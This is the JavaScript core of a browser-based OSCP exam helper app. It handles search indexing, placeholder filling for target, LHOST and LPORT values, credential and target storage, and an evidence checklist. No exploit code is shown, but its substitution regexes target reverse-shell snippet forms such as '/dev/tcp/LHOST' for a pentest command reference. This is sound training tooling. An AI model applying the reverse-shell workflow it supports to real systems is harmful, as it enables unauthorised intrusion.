window.__OSCP_CORE_STAGE__='base';

/* V19 has one search source: the reference the operator can actually see.
   Rebuild from the live DOM so text cannot drift from a hidden blob. */
function buildSearchItems(){
 const items=[],seen=new Set();
 for(const node of document.querySelectorAll('#referenceRoot details[id],#referenceRoot h2[id],#referenceRoot h3[id],#referenceRoot h4[id]')){
  if(seen.has(node.id))continue;seen.add(node.id);
  const summary=node.firstElementChild?.tagName==='SUMMARY'?node.firstElementChild:null;
  const heading=!summary&&/^H[2-4]$/.test(node.tagName||'');
  let context=[node];
  if(heading){
   let cur=node.nextElementSibling;
   while(cur&&!/^H[2-4]$/.test(cur.tagName||'')&&!cur.matches?.('details[id]')){context.push(cur);cur=cur.nextElementSibling}
  }
  const text=context.map(x=>x.textContent||'').join('\n').trim();
  /* 19 Dec 2026 reference phase: result path (ancestor sections) + first
     command preview, read from the same live DOM nodes. */
  const pathParts=[];for(let p=node.parentElement;p&&p.id!=='referenceRoot';p=p.parentElement){if(p.tagName==='DETAILS'&&p.id){const s=p.querySelector(':scope > summary')?.textContent?.replace(/\s+/g,' ').trim();if(s)pathParts.unshift(s)}}
  let firstCmd='';for(const c of context){const pre=c.matches?.('pre')?c:c.querySelector?.('pre');if(pre){firstCmd=(pre.textContent||'').split('\n').map(x=>x.trim()).find(x=>x&&!x.startsWith('#'))||'';if(firstCmd)break}}
  items.push({
   title:(summary?.textContent||node.textContent||node.id).trim(),
   anchor:node.id,
   tags:[...new Set([...text.matchAll(/\[[A-Z0-9:_.-]+\]/g)].map(x=>x[0]))],
   text,
   path:pathParts.join(' › '),
   cmd:firstCmd.slice(0,160),
   kind:'detail'
  });
 }
 /* #459/#503: methodology/desks are static template sections outside
   #referenceRoot, never indexed; add one search item per section + heading,
   routed by view (not by reference anchor). */
 const viewSections=[
  ['methodologyView','Best OSCP Methodology'],
  ['privescUnifiedView','Privilege Escalation — Ek Jagah'],
  ['adHubView','Active Directory — Ek Jagah'],
  ['serviceRouterView','Service Router']
 ];
 const tagOf=txt=>[...new Set([...(txt||'').matchAll(/\[[A-Z0-9:_.-]+\]/g)].map(x=>x[0]))];
 for(const [viewId,label] of viewSections){
  const sec=document.getElementById(viewId);if(!sec)continue;
  const full=(sec.textContent||'').replace(/\s+/g,' ').trim();
  if(full)items.push({title:label,anchor:viewId,view:viewId,tags:[...tagOf(full),...label.toLowerCase().split(/\s+/)],text:full,kind:'view'});
  for(const h of sec.querySelectorAll('h2,h3')){
   const t=(h.textContent||'').trim();if(!t)continue;
   const ctx=(h.closest('div,section,article,details')?.textContent||t).replace(/\s+/g,' ').trim().slice(0,2000);
   items.push({title:t+' — '+label,anchor:h.id||viewId,view:viewId,tags:tagOf(ctx),text:ctx,kind:'view'});
  }
 }
 return items;
}
let SEARCH_ITEMS=[];
let SEARCH_ITEMS_READY=false;
function ensureSearchItems(){
 if(!window.OSCP_REFERENCE_READY){window.OSCP_REFERENCE?.start?.();return SEARCH_ITEMS;}
 if(!SEARCH_ITEMS_READY){SEARCH_ITEMS=buildSearchItems();SEARCH_ITEMS_READY=true;window.OSCP_SEARCH_INDEX_READY=true;}
 return SEARCH_ITEMS;
}
window.OSCP_SEARCH_INDEX={ensure:ensureSearchItems,ready:()=>SEARCH_ITEMS_READY,count:()=>SEARCH_ITEMS.length};
/* R2-442: the reference hydrates in chunks; rebuild the search index once,
   150 ms after the LAST ready event, instead of a full DOM walk per chunk. */
let __refReadyT=null;
document.addEventListener('oscp-reference-ready',()=>{clearTimeout(__refReadyT);__refReadyT=setTimeout(()=>{SEARCH_ITEMS_READY=false;window.OSCP_SEARCH_INDEX_READY=false;const q=document.getElementById('globalSearch')?.value.trim();if(q)renderSearch(q)},150)});

const STORE='oscp_v16_';
const defaultSettings={TARGET:'',LHOST:'',LPORT:'4444',DOMAIN:'',DC:'',DC_IP:'',USERNAME:'',PASSWORD:''};
let settings={...defaultSettings,...safeStoredRecord(STORE+'settings',{})};
settings.PASSWORD=''; // always session-only
let persistSecrets=safeStoreGet(STORE+'persistSecrets','0')==='1';
let sessionSecrets={};
let sessionOnlyTargetIds=new Set(); // Roast #477 (2 Dec 2026): target ids whose secrets came from a legacy (v6-v12) migration in this boot — session-only until the user edits the creds field. saveTargets() must not re-persist them from sessionSecrets just because persistSecrets is on.
let targets=safeStoredArray(STORE+'targets');
/* R2-500: one shared sleep-compensation threshold for both timers (the
   Stuck timer uses the same helper with a fallback if core loads late). */
window.OSCP_SLEEP_GAP_MS=60000;
window.oscpSleepShift=function(nowMs,lastTick){return(lastTick&&nowMs-lastTick>window.OSCP_SLEEP_GAP_MS)?nowMs-lastTick:0};

const $=s=>document.querySelector(s), $$=s=>[...document.querySelectorAll(s)];
let toastTimer=0;
document.addEventListener('keydown',e=>{if(e.key==='Escape'){const t=$('#toast');if(t&&t.classList.contains('show'))hideToast()}});/* toastEscDismiss */
let __printOpened=[];window.addEventListener('beforeprint',()=>{__printOpened=[...document.querySelectorAll('details:not([open])')];__printOpened.forEach(d=>d.open=true)});window.addEventListener('afterprint',()=>{__printOpened.forEach(d=>d.open=false);__printOpened=[]});
function hideToast(){const t=$('#toast');if(!t)return;clearTimeout(toastTimer);t.classList.remove('show','toastWarn');const a=$('#toastAction'),d=$('#toastDismiss');if(a)a.hidden=true;if(d)d.hidden=true}
/* Design audit (shell #106-#109): the backup reminder is a warning, not a
   success — it gets warn semantics (toastWarn class, role=alert, ⚠ icon),
   an "Export now" action that opens the Session view, and a dismiss button,
   instead of plain text the user can neither act on nor silence. Every other
   toast keeps the old behaviour and timing; the warn toast stays 20s so the
   action is actually reachable. */
function toast(s){const t=$('#toast');if(!t)return;const msg=String(s),warn=/^Backup reminder:/.test(msg);const text=t.querySelector('.toastText');if(text)text.textContent=msg;else t.textContent=msg;const icon=t.querySelector('.toastIcon');if(icon)icon.textContent=warn?'!':'';t.classList.toggle('toastWarn',warn);t.setAttribute('role',warn?'alert':'status');t.setAttribute('aria-live',warn?'assertive':'polite');const a=$('#toastAction'),d=$('#toastDismiss');if(a)a.hidden=!warn;if(d)d.hidden=false;t.classList.add('show');clearTimeout(toastTimer);toastTimer=setTimeout(hideToast,warn?20000:Math.min(8000,Math.max(1500,msg.length*60)))}
if(window.__OSCP_CORRUPT_STORAGE__.length)setTimeout(()=>toast(`Recover ho gaya: ${window.__OSCP_CORRUPT_STORAGE__.length} kharab saved-state entr${window.__OSCP_CORRUPT_STORAGE__.length===1?'y':'ies'} — app safe defaults se start ho gaya. Details ke liye Session diagnostics dekho.`),1500);
async function copyText(s){try{if(navigator.clipboard&&navigator.clipboard.writeText){await navigator.clipboard.writeText(s);return true}}catch(e){}try{const ta=document.createElement('textarea');ta.value=s;ta.style.position='fixed';ta.style.opacity='0';document.body.appendChild(ta);ta.focus();ta.select();const ok=document.execCommand('copy');ta.remove();return ok}catch(e){return false}}
/* R2 #885 (2 Dec 2026): a toast alone is not proof a copy worked — a missed
   or overwritten toast looks like success (the Bank pattern, exam-bank.js
   copyCommand #727, writes the failure into a persistent node too).
   setCopyStatus(anchor, ok, okText, failText) writes the outcome into one
   persistent <span class="copyStatus" role="status"> placed right after the
   anchor element (the button/cell that started the copy). The node is kept
   on the anchor, so a second copy from the same caller reuses it instead of
   stacking nodes; its text stays until the next copy from that caller, so a
   failure is still visible after the toast is gone. Success is reported
   too, so the node never shows a stale failure after a later good copy.
   Every copy path in the app reports through this helper, directly or via
   guardedCopyText's opts.statusEl. */
function setCopyStatus(anchor,ok,okText,failText){
 if(!anchor||!anchor.parentNode)return false;
 let n=anchor.__oscpCopyStatus;
 if(!n||!n.isConnected){n=document.createElement('span');n.className='copyStatus';n.setAttribute('role','status');anchor.__oscpCopyStatus=n;anchor.parentNode.insertBefore(n,anchor.nextSibling);}
 n.textContent=ok?('✓ '+(okText||'Copy ho gaya')):('✗ '+(failText||'Copy blocked — text manually select karo'));
 return !!ok;
}
function switchView(id){$$('.view').forEach(v=>v.classList.toggle('active',v.id===id));const navs=$$('.navbtn').filter(b=>b.dataset.view===id);const canon=navs.find(b=>b===window.__lastNavBtn)||navs.find(b=>!b.dataset.openref)||navs[0];$$('.navbtn').forEach(b=>b.classList.toggle('active',b===canon));window.scrollTo({top:0,behavior:'auto'});if(id==='searchView') renderSearch($('#globalSearch').value);}
$$('.navbtn').forEach(b=>b.onclick=()=>{window.__lastNavBtn=b;switchView(b.dataset.view)});

/* #481: Ctrl/Cmd+K must not yank focus out of an open modal (Bank, Stuck,
   Palette, Index, Note) or out of another editable field. */
document.addEventListener('keydown',e=>{if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='k'){if(document.querySelector(window.OSCP_MODAL_SELECTOR||'.v26Backdrop.open, #examHelpBackdrop.open, #examBankModal.open, #quickNoteBackdrop.open, #examIndexBackdrop.open, #examResetModal.open'))return;if(e.target&&e.target!==$('#globalSearch')&&e.target.closest?.('input,textarea,select,[contenteditable]'))return;e.preventDefault();$('#globalSearch').focus();$('#globalSearch').select();}});
let searchInputTimer=0;
const SEARCH_INPUT_DEBOUNCE_MS=120;
function scheduleSearchInput(value){
 clearTimeout(searchInputTimer);
 const q=String(value||'');
 searchInputTimer=setTimeout(()=>{
  if(q.trim()){
   if($('#searchView').classList.contains('active'))renderSearch(q);
   else switchView('searchView');
  }else if($('#searchView').classList.contains('active'))renderSearch('');
 },SEARCH_INPUT_DEBOUNCE_MS);
}
$('#globalSearch').addEventListener('input',e=>scheduleSearchInput(e.target.value));
/* Design audit (views-b #96-#100): the Search view has its own visible input,
   kept in sync with the top-bar #globalSearch both ways. Typing in either
   filters through the same debounced renderSearch path; example chips fill
   the query; clear buttons empty both fields. */
function syncSearchInputs(q){const v=String(q||'');const view=$('#searchViewInput');if(view&&view.value!==v)view.value=v;const vc=$('#searchViewClear');if(vc)vc.hidden=!v;const gc=$('#globalSearchClear');if(gc)gc.hidden=!v}
function setSearchQuery(v,focusEl){clearTimeout(searchInputTimer);$('#globalSearch').value=v;syncSearchInputs(v);if($('#searchView').classList.contains('active'))renderSearch(v);else if(String(v).trim())switchView('searchView');if(focusEl)focusEl.focus()}
$('#globalSearch').addEventListener('input',e=>syncSearchInputs(e.target.value));
const searchViewInputEl=$('#searchViewInput');
if(searchViewInputEl){
 searchViewInputEl.addEventListener('input',e=>{const v=e.target.value;$('#globalSearch').value=v;syncSearchInputs(v);scheduleSearchInput(v)});
 searchViewInputEl.addEventListener('keydown',e=>{if(e.key==='Enter'){e.preventDefault();const first=$('#searchResults [data-open]');if(first)first.click()}});
}
const searchViewClearEl=$('#searchViewClear');if(searchViewClearEl)searchViewClearEl.onclick=()=>setSearchQuery('',searchViewInputEl);
const globalSearchClearEl=$('#globalSearchClear');if(globalSearchClearEl)globalSearchClearEl.onclick=()=>setSearchQuery('',$('#globalSearch'));
$$('[data-search-example]').forEach(b=>b.onclick=()=>setSearchQuery(b.dataset.searchExample,searchViewInputEl));
const toastActionEl=$('#toastAction');if(toastActionEl)toastActionEl.onclick=()=>{hideToast();switchView('sessionView')};
const toastDismissEl=$('#toastDismiss');if(toastDismissEl)toastDismissEl.onclick=hideToast;

function normCore(s){if(window.OSCP_SEARCH_CORE?.norm)return window.OSCP_SEARCH_CORE.norm(s);return (s||'').toLowerCase().replace(/[^a-z0-9:_\-\[\]\.\/ ]+/g,' ').replace(/\s+/g,' ').trim()}
function fuzzyScore(item,q){if(window.OSCP_SEARCH_CORE?.fuzzyScore)return window.OSCP_SEARCH_CORE.fuzzyScore(item,q);q=normCore(q).trim();if(!q)return 0;const _t=q.split(/\s+/).filter(Boolean);if(_t.length>8)q=_t.slice(0,8).join(' ');const title=normCore(item.title),tags=normCore((item.tags||[]).join(' ')),body=normCore(item.text);let score=0;if(title===q)score+=100;if(tags.includes(q))score+=80;if(title.includes(q))score+=55;if(body.includes(q))score+=20;const toks=q.split(/\s+/).filter(Boolean);for(const t of toks){if(tags.includes(t))score+=25;if(title.includes(t))score+=18;if(body.includes(t))score+=5;}return score}
function esc(s){return window.OSCP_UTILS.escapeHtml(s)}
function validRecordId(v){return typeof v==='string'&&/^[A-Za-z0-9._:-]{1,160}$/.test(v)}
function plainRecord(v){return !!v&&typeof v==='object'&&!Array.isArray(v)}
async function resolveReferenceAnchor(anchor,timeout=12000){
 const direct=document.getElementById(anchor);if(direct)return direct;
 const deadline=Date.now()+Math.max(500,Number(timeout)||12000);
 while(Date.now()<deadline){
  const now=document.getElementById(anchor);if(now)return now;
  try{
   const api=window.OSCP_REFERENCE;
   if(api?.waitForAnchor){const el=await api.waitForAnchor(anchor,{timeout:Math.max(500,deadline-Date.now())});if(el)return el;if(api.error?.())break}
   else api?.start?.();
  }catch(_){}
  await new Promise(r=>setTimeout(r,40));
 }
 return document.getElementById(anchor);
}
function expandReferenceAncestors(el){
 const details=[];let cur=el;
 while(cur){if(cur.tagName==='DETAILS')details.push(cur);cur=cur.parentElement}
 details.reverse().forEach(d=>{d.open=true});
 return details.length;
}
function openRef(anchor){
 /* #811/#812: fail fast on unknown anchors instead of a silent 12 s poll.
    The known set is the search index (same payload the anchor test checks)
    plus every id already in the main document. If the anchor lives inside
    one of the two AD iframe documents, deep-link into that view instead —
    openRef can never reach iframe ids from the main document. */
 try{
  const frameHit=(()=>{for(const id of ['bloodhoundAclView','adCommandsQuickRefView']){try{const f=document.getElementById(id)?.querySelector('iframe');if(f?.contentDocument?.getElementById(anchor))return id}catch(_){}}return ''})();
  if(frameHit){switchView(frameHit,{anchor});return Promise.resolve(true)}
  let known=null;try{if(window.OSCP_REFERENCE_READY)known=ensureSearchItems().map(x=>x.anchor)}catch(_){known=null}
  if(known&&!known.includes(anchor)&&!document.getElementById(anchor)){
   const msg='Reference section nahi mila: '+anchor+' — anchor check karo, ya AD iframe sections ke liye BloodHound ACL / AD Commands kholo.';
   toast(msg);try{const l=safeStoredArray('oscp_v16_attemptLedger');l.push({at:new Date().toISOString(),action:'openRef failed',target:anchor});safeStoreSet('oscp_v16_attemptLedger',JSON.stringify(l.slice(-50)))}catch(_){}try{window.OSCP_RUNTIME_DIAGNOSTICS?.record?.('openRef failed',anchor)}catch(_){} /* #906: failed jumps surface in Session diagnostics */ return Promise.resolve(false);
  }
 }catch(_){}
 switchView('referenceView');
 return resolveReferenceAnchor(anchor).then(el=>{
  if(!el){toast('Reference section load nahi ho saka: '+anchor);try{window.OSCP_RUNTIME_DIAGNOSTICS?.record?.('openRef failed',anchor)}catch(_){}return false}
  expandReferenceAncestors(el);
  el.scrollIntoView({behavior:'smooth',block:'start'});el.classList.add('highlight');setTimeout(()=>el.classList.remove('highlight'),1800);
  return true;
 }).catch(e=>{console.error('[OSCP] openRef failed',anchor,e);toast('Reference navigation fail ho gaya: '+anchor);try{window.OSCP_RUNTIME_DIAGNOSTICS?.record?.('openRef failed',anchor)}catch(_){}try{const l=safeStoredArray('oscp_v16_attemptLedger');l.push({at:new Date().toISOString(),action:'openRef failed',target:anchor});safeStoreSet('oscp_v16_attemptLedger',JSON.stringify(l.slice(-50)))}catch(_){}return false});
}


function saveSettings(){const persistent={...settings};delete persistent.PASSWORD;const prev=JSON.stringify(safeStoredJSON(STORE+'settings',null));const ok=safeStoreSet(STORE+'settings',JSON.stringify(persistent));renderPlaceholders();applyPlaceholders();if(!ok)toast('Settings save FAIL — browser storage available nahi hai');else if(JSON.stringify(persistent)!==prev)toast('Placeholders apply ho gaye')}
const fields=[['TARGET','Target IP'],['LHOST','LHOST'],['LPORT','LPORT'],['DOMAIN','Domain'],['DC','DC hostname'],['DC_IP','DC IP'],['USERNAME','Username']];
function renderSettings(){ $('#settingsGrid').innerHTML=fields.map(([k,l])=>`<div class="field"><label>${l}</label><input data-setting="${k}" autocomplete="off" spellcheck="false" value="${esc(settings[k]||'')}"></div>`).join('');$$('[data-setting]').forEach(i=>i.oninput=()=>settings[i.dataset.setting]=i.value);$('#persistSecrets').checked=persistSecrets;}
function renderPlaceholders(){}
function substitute(raw){
 let s=String(raw??'');const m={TARGET:settings.TARGET,LHOST:settings.LHOST,LPORT:settings.LPORT,DOMAIN:settings.DOMAIN,DC:settings.DC,DC_IP:settings.DC_IP,USERNAME:settings.USERNAME};
 // Replace explicit value placeholders only. Never rewrite command keywords, shell // variable names (for example `export DOMAIN=...` / `set LHOST ...`), `%USERNAME%`,
 // or conceptual labels such as TARGET/DOMAIN in decision trees.
 /* R2-513: <IP> is prose, not a placeholder — the old list rewrote it inside
    explanatory text. $TARGET / TARGET_IP / <TARGET> still substitute. */
 const explicit=[[/\$TARGET\b|\bTARGET_IP\b|<TARGET>/g,m.TARGET],[/\$IP\b/g,m.TARGET],[/\$LHOST\b|<LHOST>/g,m.LHOST],[/\$LPORT\b|<LPORT>/g,m.LPORT],[/\$DOMAIN\b|<DOMAIN>/g,m.DOMAIN],[/\$DC_IP\b|<DC_IP>/g,m.DC_IP],[/\$DC\b|<DC>/g,m.DC],[/\$USERNAME\b|<USERNAME>/g,m.USERNAME],[/\$USER\b/g,m.USERNAME],[/\$RHOST\b/g,m.TARGET]];
 for(const [re,v] of explicit)if(v)s=s.replace(re,v);
 // A few legacy snippets use bare placeholders as URL/UNC or payload values.
 // Replace only the value position so the surrounding command grammar stays intact.
 if(m.TARGET)s=s.replace(/(https?:\/\/)TARGET(?=[:/\s'\"]|$)/g,`$1${m.TARGET}`);
 if(m.LHOST){s=s.replace(/(https?:\/\/)LHOST(?=[:/\s'\"]|$)/g,`$1${m.LHOST}`).replace(/(\\\\)LHOST(?=[\\/])/g,`$1${m.LHOST}`).replace(/(\/dev\/tcp\/)LHOST(?=\/)/g,`$1${m.LHOST}`).replace(/\bLHOST=LHOST\b/g,`LHOST=${m.LHOST}`).replace(/\bset\s+LHOST\s+LHOST\b/gi,`set LHOST ${m.LHOST}`);}
 if(m.LPORT){s=s.replace(/\bLPORT=LPORT\b/g,`LPORT=${m.LPORT}`).replace(/\bset\s+LPORT\s+LPORT\b/gi,`set LPORT ${m.LPORT}`);}
 if(m.USERNAME)s=s.replace(/(-u\s+)(?:user)(\b)/g,`$1${m.USERNAME}$2`).replace(/DOMAIN\/user/g,(m.DOMAIN||'DOMAIN')+'/'+m.USERNAME);
 return s;}
let __prepareCodeQueued=false,__prepareCodeDirty=false;
function prepareCode(){
 /* R2-514: a call while a pump is running used to return early and strand the
    new blocks (queued stayed true, new blocks never processed). Record the
    dirty flag and restart with a fresh block list when the pump finishes. */
 if(__prepareCodeQueued){__prepareCodeDirty=true;return}
 __prepareCodeQueued=true;
 const blocks=[...document.querySelectorAll('#referenceRoot pre')].sort((a,b)=>{const inView=e=>{const r=e.getBoundingClientRect();return r.top<innerHeight&&r.bottom>0?0:1};return inView(a)-inView(b)});let i=0;
 /* R2-514: expose a ready count — TOTAL is the block list for this run,
    DONE advances each tick, so a stalled pump is visible (DONE < TOTAL)
    instead of a bare not-ready flag. */
 window.OSCP_CODE_BLOCKS_TOTAL=blocks.length;window.OSCP_CODE_BLOCKS_DONE=0;
 const pump=()=>{
  const end=Math.min(i+24,blocks.length);
  for(;i<end;i++){
   const pre=blocks[i];if(!pre.isConnected)continue; /* detached by a re-render — skip */
   const code=pre.querySelector('code');if(!code)continue;
   if(!code.dataset.raw)code.dataset.raw=code.textContent;
   renderRefCode(code);
   if(!pre.querySelector('.copybtn')){const b=document.createElement('button');b.className='copybtn noPrint';b.textContent='Copy karo';b.onclick=async()=>{if(pre.dataset.copyPlain==='true'){const ok=await copyText(code.textContent);setCopyStatus(b,ok,'Configuration copy ho gaya','Browser ne copy block kiya — text manually select karo');toast(ok?'Configuration copy ho gaya':'Browser ne copy block kiya — text manually select karo');return}await guardedCopyText(sanitizeUnicode(code.textContent),'Reference snippet',null,{allowPlaceholders:true,statusEl:b})};pre.appendChild(b);const rb=document.createElement('button');rb.className='copybtn rawCopy noPrint';rb.textContent='Raw';rb.title='Bina bhara hua template copy karo';rb.onclick=async()=>{const ok=await copyText(sanitizeUnicode(code.dataset.raw||''));setCopyStatus(rb,ok,'Raw template copy ho gaya','Copy browser ne rok diya')};pre.appendChild(rb)}
  }
  window.OSCP_CODE_BLOCKS_DONE=i;
  if(i<blocks.length)setTimeout(pump,0);else{__prepareCodeQueued=false;window.OSCP_CODE_BLOCKS_READY=true;if(__prepareCodeDirty){__prepareCodeDirty=false;prepareCode()}}
 };
 setTimeout(pump,0);
}
/* 19 Dec 2026 reference phase: filled values shown in place; any
   variable still unfilled is highlighted so a half-filled command is
   never copied silently. Copy uses textContent (filled); Raw button
   copies dataset.raw. $PASS/$PASSWORD are never filled (self-test:
   reference substitution must not inject a password) — they stay
   highlighted for manual entry. */
function renderRefCode(code){const filled=substitute(code.dataset.raw||'');const parts=filled.split(/(\$(?:IP|TARGET|RHOST|LHOST|LPORT|DOMAIN|DC_IP|DC|USERNAME|USER|PASS|PASSWORD)\b)/g);code.replaceChildren(...parts.map(part=>{if(/^\$/.test(part)){const m=document.createElement('mark');m.className='unfilledVar';m.textContent=part;return m}return document.createTextNode(part)}))}
function applyPlaceholders(){ $$('#referenceRoot pre code').forEach(code=>{if(code.dataset.raw)renderRefCode(code)});}

function applySecretPersistence(want){persistSecrets=!!want;safeStoreSet(STORE+'persistSecrets',persistSecrets?'1':'0');saveTargets();if(typeof saveOps==='function')saveOps();return persistSecrets}
$('#saveSettings').onclick=saveSettings;$('#persistSecrets').onchange=e=>{const want=!!e.target.checked;if(want&&!confirm('Secrets is browser me persist karun?\n\nIsse target/credential secret fields is profile ke localStorage me plaintext me store honge. Session-only secrets behtar hain, jab tak tum ye risk jaan-boojh kar accept na karo.')){e.target.checked=false;return}applySecretPersistence(want);toast(want?'Secret persistence on — plaintext localStorage ka risk accept kiya gaya':'Secret persistence off ho gaya — saved target aur credential secret fields saaf kar diye gaye')};
function resetSettingsOnly(){
 if(!confirm('Sirf placeholder/settings reset karun? Targets, credentials, evidence, reports aur recovery snapshots bache rahenge. Secret persistence off ho jayega.'))return;
 settings={...defaultSettings};settings.PASSWORD='';
 applySecretPersistence(false);
 
 const persistent={...settings};delete persistent.PASSWORD;safeStoreSet(STORE+'settings',JSON.stringify(persistent));
 renderSettings();renderPlaceholders();applyPlaceholders();
 toast('Settings reset ho gaye — exam data safe raha');
}
$('#resetSettingsOnly').onclick=resetSettingsOnly;

const statusKeys=[['tcp','Full TCP'],['udp','Useful UDP'],['web','Web/vhost'],['creds','Creds test kiye'],['foothold','Foothold mila'],['local','local.txt'],['privesc','PrivEsc'],['proof','proof.txt']];
/* Target export is bound later by the current secret-free export layer. */




const evidence=['Target IP/hostname record kiya','Exact vuln/misconfiguration record ki','Exact commands record kiye','Exploit modifications save kiye','Credentials + source record kiya','local.txt original location se liya','Local flag submit kiya','Local screenshot me proof + IP hai','PrivEsc reasoning record ki','root/SYSTEM confirm kiya','proof.txt original location se liya','Proof flag submit kiya','Proof screenshot me proof + IP hai','Pivot/routes record kiye','Steps bina yaad ke reproduce ho sakte hain'];
function makeEvidenceTemplate(){return `============================================================\nTARGET\n============================================================\nIP: ${settings.TARGET||'TARGET'}\nHOSTNAME:\nOS / ROLE:\nDOMAIN: ${settings.DOMAIN||''}\n\nENUMERATION\nTCP PORTS:\nUDP PORTS:\nHOSTNAMES / VHOSTS:\nEXACT VERSIONS:\nINTERNAL SERVICES:\n\nCREDENTIALS\nUSER:\nSECRET TYPE:\nSOURCE:\nVALIDATED ON:\nACCESS GAINED:\n\nFOOTHOLD\nVECTOR:\nPREREQUISITES VALIDATED:\nEXACT COMMANDS:\nINITIAL USER:\nLOCAL.TXT:\nSCREENSHOT:\n\nPRIVILEGE ESCALATION\nVECTOR:\nWHY IT WORKS:\nVALIDATION:\nEXPLOIT COMMANDS:\nROOT / SYSTEM CONFIRMED:\nPROOF.TXT:\nSCREENSHOT:\n\nPIVOT / LATERAL\nROUTES:\nTUNNEL:\nNEW HOSTS:\nNEW CREDS:\n\nNEXT 3 ACTIONS\n1.\n2.\n3.\n`}

$('#collapseDetails').onclick=()=>$$('#referenceRoot details,#refReaderToc details').forEach(d=>d.open=false);$('#expandDetails').onclick=()=>$$('#referenceRoot details,#refReaderToc details').forEach(d=>d.open=true);
/* 19 Dec 2026: single warm Parchment look only (user removed the 3 theme
   modes); no theme toggle exists anywhere in the app. */


/* ===== V7 Operations Layer ===== */
window.__OSCP_CORE_STAGE__='v7';
const V7_SERVICES=['SMB','WINRM','RDP','SSH','MSSQL','LDAP','KERBEROS','WEB'];
const V7_MATRIX_STATES=['untested','valid','admin','failed','blocked','inconclusive']; /* #76: inconclusive = tested but the result could not be decided; still counts as debt */
const V7_SIGNALS=[
 ['web','Web surface mili','[WEB:ENUM]'],['creds','Credential mila','[CREDS:FANOUT]'],['linux-shell','Linux shell mila','[LINUX:TREE]'],['windows-shell','Windows shell mila','[WIN:TREE]'],['domain-creds','Domain credentials mile','[AD:FLOW]'],['sudo','sudo clue mila','[LINUX:SUDO]'],['suid','SUID/custom binary mila','[LINUX:SUID]'],['systemd','cron/systemd','[LINUX:SYSTEMD]'],['container','Docker/LXC/NFS','[LINUX:CONTAINER]'],['seimp','SeImpersonate','[WIN:SEIMPERSONATE]'],['service','Windows service clue','[WIN:SERVICE]'],['task','Scheduled task clue','[WIN:TASK]'],['dpapi','DPAPI/credential store clue','[WIN:DPAPI]'],['bloodhound','BloodHound edge mila','[AD:ACL]'],['adcs','AD CS clue mila','[AD:ADCS]'],['internal','Internal subnet/service mila','[PIVOT:FLOW]'],['local-proof','local.txt mil gaya','[EVIDENCE:PACKET]'],['proof','proof.txt mil gaya','[EVIDENCE:PACKET]']
];
const V7_EVIDENCE=[['enumRecorded','Enumeration record ki'],['footholdRecorded','Foothold/vector record kiya'],['commandsRecorded','Exact commands record kiye'],['localRead','local.txt original location par padha'],['localSubmitted','local flag submit kiya'],['localScreenshot','Local screenshot me proof + IP hai'],['privescRecorded','PrivEsc reasoning record ki'],['proofRead','proof.txt original location par padha'],['proofSubmitted','proof flag submit kiya'],['proofScreenshot','Proof screenshot me proof + IP hai'],['reproducible','Steps bina yaad ke reproduce ho sakte hain']];

let activeTargetId=safeStoreGet(STORE+'activeTarget','')||'';
let credentials=safeStoredArray(STORE+'credentials');
let sessionCredentialSecrets={};
let sessionOnlyCredIds=new Set(); // Roast #477 (2 Dec 2026): same as sessionOnlyTargetIds, for credential secrets; saveOps() must not re-persist them.
let favorites=safeStoredArray(STORE+'favorites');
let preflightData=safeStoredJSON(STORE+'preflight',null);
let reportDebounce=null;

function upgradeTarget(t){
 t=plainRecord(t)?t:{};
 t.status=plainRecord(t.status)?t.status:{};
 t.next=Array.isArray(t.next)?t.next.slice(0,3).map(v=>String(v??'')):['','',''];while(t.next.length<3)t.next.push('');
 t.signals=Array.isArray(t.signals)?t.signals.map(v=>String(v??'')).filter(Boolean):[];
 t.findings=Array.isArray(t.findings)?t.findings.filter(plainRecord):[];
 t.path=Array.isArray(t.path)?t.path.filter(plainRecord):[];
 t.evidence=plainRecord(t.evidence)?t.evidence:{};
 t.stage=typeof t.stage==='string'&&t.stage?t.stage:'enumeration';
 t.confidence=typeof t.confidence==='string'&&t.confidence?t.confidence:'unconfirmed';
 const reportDefaults={title:'',foothold:'',privesc:'',commands:'',screens:'',remediation:'',reviewNeeded:false,controlPanelObjectives:''};t.report=plainRecord(t.report)?{...reportDefaults,...t.report}:reportDefaults;
 t.notes=typeof t.notes==='string'?t.notes:String(t.notes??'');t.role=typeof t.role==='string'&&t.role?t.role:'unknown';
 t.ip=typeof t.ip==='string'?t.ip:String(t.ip??'');t.host=typeof t.host==='string'?t.host:String(t.host??'');
 t.creds=typeof t.creds==='string'?t.creds:'';return t;
}
targets=targets.map(upgradeTarget);
/* R2 #476 (3 Dec 2026): the v6 legacy migration block was deleted — state-migration.js (load position 05, before this core at 06) already migrates v6 state to v16 and removes the old keys, so this block could only fire for records it skipped. */
if(!activeTargetId&&targets.length)activeTargetId=targets[0].id;
targets.forEach(t=>{if(t.creds)sessionSecrets[t.id]=t.creds;if(!persistSecrets)t.creds=''});

function newTarget(){return upgradeTarget({id:crypto.randomUUID?crypto.randomUUID():Date.now()+'-'+Math.random(),ip:'',host:'',role:'unknown',notes:'',next:['','',''],status:{},creds:'',updated:Date.now()})}
function saveTargets(){targets=targets.map(upgradeTarget);targets.forEach(t=>{if(t.stage==='complete'&&evidenceMissing(t).length)t.stage='in-progress'});const arr=targets.map(t=>({...t,creds:persistSecrets&&!sessionOnlyTargetIds.has(t.id)?(sessionSecrets[t.id]||t.creds||''):''}));safeStoreSet(STORE+'targets',JSON.stringify(arr));safeStoreSet(STORE+'activeTarget',activeTargetId||'');renderOpsSelectors();renderSessionStats()}
function saveOps(){safeStoreSet(STORE+'favorites',JSON.stringify(favorites));const cleanCreds=credentials.map(c=>({...c,secret:persistSecrets&&!sessionOnlyCredIds.has(c.id)?(sessionCredentialSecrets[c.id]||c.secret||''):''}));safeStoreSet(STORE+'credentials',JSON.stringify(cleanCreds));if(preflightData)safeStoreSet(STORE+'preflight',JSON.stringify(preflightData));renderSessionStats()}
credentials=credentials.filter(plainRecord).map(c=>({...c,checks:plainRecord(c.checks)?c.checks:{},scope:['domain','local','application'].includes(c.scope)?c.scope:'domain',secret:typeof c.secret==='string'?c.secret:'',user:typeof c.user==='string'?c.user:String(c.user??''),domain:typeof c.domain==='string'?c.domain:String(c.domain??'')}));
credentials.forEach(c=>{if(c.secret)sessionCredentialSecrets[c.id]=c.secret;if(!persistSecrets)c.secret=''});

function activeTarget(){return targets.find(t=>t.id===activeTargetId)||null}
